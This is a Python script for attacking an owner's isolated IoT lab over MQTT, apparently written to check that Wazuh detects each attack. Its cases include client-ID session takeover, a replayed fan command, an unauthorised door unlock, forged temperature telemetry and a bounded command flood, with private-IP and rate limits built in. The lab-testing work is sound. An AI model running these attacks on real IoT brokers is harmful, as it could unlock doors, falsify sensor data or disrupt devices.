"""Bounded attacks for the owner's isolated IoT lab. Run from Kali only."""
import argparse
from datetime import datetime, timezone
import ipaddress
import json
from pathlib import Path
import queue
import socket
import ssl
import sys
import time
import uuid

HERE = Path(__file__).resolve().parent
ESP32_TOPIC = 'lab/requests/node-red/esp32-s3-01'
# Backwards-compatible name used by the existing offline package tests.
TOPIC = ESP32_TOPIC
PLUG_REQUEST_TOPIC = 'lab/requests/lab-rate-test/plug-01'
DOOR_TOPIC = 'lab/devices/door-01/commands'
TEMPERATURE_TOPIC = 'lab/devices/temperature-01/telemetry'


def log(event, **fields):
    print(json.dumps({'utc': datetime.now(timezone.utc).isoformat(), 'event': event, **fields}), flush=True)


def netburst(port, passwords, tls_name):
    """Bounded MQTT session-takeover burst against the virtual plug identity only."""
    import paho.mqtt.client as mqtt

    attempts, connected, rejected = 24, 0, 0
    started = time.monotonic()
    for number in range(1, attempts + 1):
        ready = queue.Queue(maxsize=1)
        client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id='plug-01',
                             protocol=mqtt.MQTTv5)
        client.username_pw_set('plug-01', passwords['plug-01'])
        client.tls_set_context(ssl.create_default_context(cafile=str(HERE / 'ca.pem')))
        client.on_connect = lambda c, u, f, r, p: ready.put(r.value)
        loop_started = False
        try:
            client.connect(tls_name, port, keepalive=10)
            client.loop_start()
            loop_started = True
            result = ready.get(timeout=5)
            if result == 0:
                connected += 1
                # Let the broker accept the new authenticated session, then release it.
                time.sleep(0.01)
            else:
                rejected += 1
                log('session_takeover_rejected', number=number, total=attempts,
                    target='plug-01', reason_code=result)
        except (OSError, RuntimeError, queue.Empty) as exc:
            rejected += 1
            log('session_takeover_failed', number=number, total=attempts,
                target='plug-01', error=type(exc).__name__)
        finally:
            try:
                client.disconnect()
            except (OSError, RuntimeError):
                pass
            if loop_started:
                client.loop_stop()
        if number < attempts:
            time.sleep(0.01)
    elapsed = time.monotonic() - started
    log('finished', case='netburst', attempts=attempts, mqtt_connected=connected,
        rejected=rejected, target='plug-01', simulated=True,
        elapsed_seconds=round(elapsed, 2),
        note='Bounded MQTT client-ID takeover test. Mosquitto may briefly disconnect the virtual plug session; it reconnects automatically. No physical device is targeted.')


def sensor_event(run_id):
    now = datetime.now(timezone.utc).isoformat().replace('+00:00', 'Z')
    return {
        'schema_version': 1,
        'event_id': uuid.uuid4().hex,
        'boot_id': 'kali-' + run_id[:24],
        'sequence': 1,
        'device_timestamp': now,
        'device_id': 'temperature-01',
        'source': 'simulator',
        'simulated': True,
        'device_type': 'temperature',
        'mode': 'normal',
        'event_type': 'telemetry',
        'result': 'success',
        'correlation_id': run_id,
        'payload': {
            'health': 'OK',
            'temperature_c': 180.0,
            'humidity_percent': 145.0,
        },
    }


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('case', choices=['acl', 'replay', 'light', 'netburst', 'door', 'sensor-spoof', 'cmdflood'])
    parser.add_argument('--execute', action='store_true')
    parser.add_argument('--on', action='store_true', help='Replay case: first command turns fan 1 ON; default OFF')
    parser.add_argument('--port', type=int, default=8883,
                        help='netburst MQTT TLS destination port (default: 8883)')
    parser.add_argument('--count', type=int, default=25,
                        help='cmdflood command count (default: 25, max: 25)')
    parser.add_argument('--interval', type=float, default=0.2,
                        help='cmdflood delay between commands in seconds (default: 0.2)')
    parser.add_argument('--cmdflood-state', choices=['on', 'off'], default='on',
                        help='final state requested from virtual plug during cmdflood (default: on)')
    args = parser.parse_args()
    if not sys.platform.startswith('linux'):
        parser.error('Run this attacker script on Kali Linux only')
    try:
        config = json.loads((HERE / 'config.private.json').read_text(encoding='utf-8'))
        host = str(ipaddress.ip_address(config['host_ip']))
        passwords = config['passwords']
    except (OSError, ValueError, KeyError, TypeError):
        parser.error('Invalid private lab config; check host_ip and passwords fields')
    if not ipaddress.ip_address(host).is_private or ipaddress.ip_address(host).is_loopback:
        parser.error('Private lab host IP required')
    if args.case == 'cmdflood' and not 1 <= args.count <= 25:
        parser.error('--count for cmdflood must be between 1 and 25')
    if args.case == 'cmdflood' and not 0.05 <= args.interval <= 2:
        parser.error('--interval for cmdflood must be between 0.05 and 2 seconds')

    run_id = uuid.uuid4().hex
    principal = ('lab-denied-test' if args.case == 'acl' else
                 'command-gateway' if args.case == 'door' else
                 'temperature-01' if args.case == 'sensor-spoof' else
                 'lab-rate-test' if args.case == 'cmdflood' else
                 'plug-01' if args.case == 'netburst' else
                 'node-red' if args.case in ('replay', 'light') else None)
    log('plan', case=args.case, host=host, port=(args.port if args.case == 'netburst' else 8883), run_id=run_id,
        executed=args.execute, principal=principal,
        cmdflood_state=args.cmdflood_state if args.case == 'cmdflood' else None,
        assumption=('command-gateway credential is treated as compromised in this lab scenario'
                    if args.case == 'door' else
                    'temperature-01 device credential is treated as compromised in this lab scenario'
                    if args.case == 'sensor-spoof' else
                    'plug-01 MQTT credential is treated as compromised in this lab scenario'
                    if args.case == 'netburst' else None))
    if not args.execute:
        return
    if args.case == 'netburst':
        if 'plug-01' not in passwords:
            parser.error('Private config needs the plug-01 lab credential for the bounded virtual-device session test')
        tls_name = 'iot-broker.lab'
        if socket.gethostbyname(tls_name) != host:
            parser.error('Map iot-broker.lab to the configured host IP in /etc/hosts')
        return netburst(args.port, passwords, tls_name)
    if principal not in passwords:
        parser.error('Private config has no password for the selected lab principal: ' + str(principal))

    tls_name = 'iot-broker.lab'
    if socket.gethostbyname(tls_name) != host:
        parser.error('Map iot-broker.lab to the configured host IP in /etc/hosts')
    import paho.mqtt.client as mqtt

    ready, pubacks = queue.Queue(), queue.Queue()
    client = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2, client_id='kali-' + run_id,
                         protocol=mqtt.MQTTv5)
    client.username_pw_set(principal, passwords[principal])
    client.tls_set_context(ssl.create_default_context(cafile=str(HERE / 'ca.pem')))
    client.on_connect = lambda c, u, f, r, p: ready.put(r.value)
    client.on_publish = lambda c, u, m, r, p: pubacks.put((m, r.value))
    client.connect(tls_name, 8883, 20)
    client.loop_start()
    try:
        code = ready.get(timeout=10)
        log('mqtt_connected', actor=principal, reason_code=code)
        if code != 0:
            raise RuntimeError('MQTT authentication rejected')

        if args.case == 'sensor-spoof':
            event = sensor_event(run_id)
            info = client.publish(TEMPERATURE_TOPIC, json.dumps(event, separators=(',', ':')),
                                  qos=1, retain=False)
            if info.rc != 0:
                raise RuntimeError('Publish was not enqueued')
            mid, ack = pubacks.get(timeout=10)
            if mid != info.mid:
                raise RuntimeError('Unexpected PUBACK message ID')
            log('forged_telemetry_published', actor=principal, device_id='temperature-01',
                topic=TEMPERATURE_TOPIC, correlation_id=run_id, temperature_c=180.0,
                humidity_percent=145.0, reason_code=ack,
                note='PUBACK means broker accepted the packet; Wazuh 110104 must confirm anomaly detection.')
            return

        if args.case == 'cmdflood':
            # This is a bounded command-rate test against the virtual smart plug.
            # It never publishes to the physical ESP32 namespace.
            for index in range(args.count):
                cid = f"{run_id}-{index + 1}"
                issued = datetime.now(timezone.utc).isoformat().replace('+00:00', 'Z')
                command = {'command_id': cid, 'issued_at': issued, 'ttl_seconds': 30,
                           'action': 'set_state', 'on': args.cmdflood_state == 'on'}
                info = client.publish(PLUG_REQUEST_TOPIC, json.dumps(command, separators=(',', ':')),
                                      qos=1, retain=False)
                if info.rc != 0:
                    raise RuntimeError('Publish was not enqueued')
                mid, ack = pubacks.get(timeout=10)
                if mid != info.mid:
                    raise RuntimeError('Unexpected PUBACK message ID')
                log('command_flood_published', number=index + 1, total=args.count,
                    command_id=cid, actor=principal, topic=PLUG_REQUEST_TOPIC,
                    target='plug-01', reason_code=ack)
                if index + 1 < args.count:
                    time.sleep(args.interval)
            log('finished', case='cmdflood', target='plug-01', published=args.count,
                requested_state=args.cmdflood_state,
                note='Bounded control-command flood against the virtual plug; at most 20 commands are forwarded in 10 seconds.')
            return

        if args.case == 'door':
            now = datetime.now(timezone.utc).isoformat().replace('+00:00', 'Z')
            command = {'command_id': run_id, 'issued_at': now, 'ttl_seconds': 30,
                       'action': 'set_lock', 'locked': False}
            topic = DOOR_TOPIC
            sends = 1
        elif args.case == 'light':
            for suffix, fields in [('mode', {'action': 'set_light_mode', 'mode': 'manual'}),
                                   ('off', {'action': 'set_light', 'on': False})]:
                cid = run_id + '-' + suffix
                raw = json.dumps(dict(fields, command_id=cid, issued_at_epoch=int(time.time())))
                info = client.publish(ESP32_TOPIC, raw, qos=1, retain=False)
                if info.rc != 0:
                    raise RuntimeError('Publish was not enqueued')
                mid, ack = pubacks.get(timeout=10)
                if mid != info.mid:
                    raise RuntimeError('Unexpected PUBACK message ID')
                log('publish_ack', command_id=cid, actor=principal, reason_code=ack,
                    action=fields['action'])
                time.sleep(2)
            log('finished', note='Two light requests only; verify the actual Wazuh case and device state.')
            return
        else:
            command = {'command_id': run_id, 'issued_at_epoch': int(time.time()),
                       'action': 'set_fan', 'fan': 1,
                       'on': args.on if args.case == 'replay' else False}
            topic = ESP32_TOPIC
            sends = 3 if args.case == 'acl' else 2

        raw = json.dumps(command, separators=(',', ':'))
        for index in range(sends):
            info = client.publish(topic, raw, qos=1, retain=False)
            if info.rc != 0:
                raise RuntimeError('Publish was not enqueued')
            mid, ack = pubacks.get(timeout=10)
            if mid != info.mid:
                raise RuntimeError('Unexpected PUBACK message ID')
            log('publish_ack', number=index + 1, command_id=run_id, actor=principal,
                topic=topic, reason_code=ack)
            if index + 1 < sends:
                time.sleep(2)
        log('finished', note='PUBACK is broker response only. Verify Wazuh and SOAR before claiming a device effect.')
    finally:
        client.disconnect()
        client.loop_stop()


if __name__ == '__main__':
    main()
